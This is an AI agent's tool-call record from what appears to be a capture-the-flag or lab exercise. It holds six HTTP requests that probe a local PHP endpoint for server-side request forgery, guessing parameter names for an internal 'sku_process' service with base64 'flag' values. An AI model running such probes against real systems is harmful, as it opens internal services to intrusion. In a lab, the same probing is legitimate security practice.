# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"pr_blob","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?blob=ZmxhZw=="},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_process 参数名 blob 探测","tool_name":"do_http_request"},{"identifier":"pr_file","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?file=ZmxhZw=="},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_process 参数名 file 探测","tool_name":"do_http_request"},{"identifier":"pr_image","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?image=ZmxhZw=="},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_process 参数名 image 探测","tool_name":"do_http_request"},{"identifier":"pr_jpg","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?jpg=ZmxhZw=="},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_process 参数名 jpg 探测","tool_name":"do_http_request"},{"identifier":"pr_sku","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?sku=TRF123"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_process 参数名 sku 探测","tool_name":"do_http_request"},{"identifier":"pr_method","params":{"form":{"method":"POST","url":"http://127.0.0.1:4455/sku_process"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"应用是否接受 method 参数改变后端请求方法","tool_name":"do_http_request"}],"identifier":"probe_sku_process_param_names"}
```

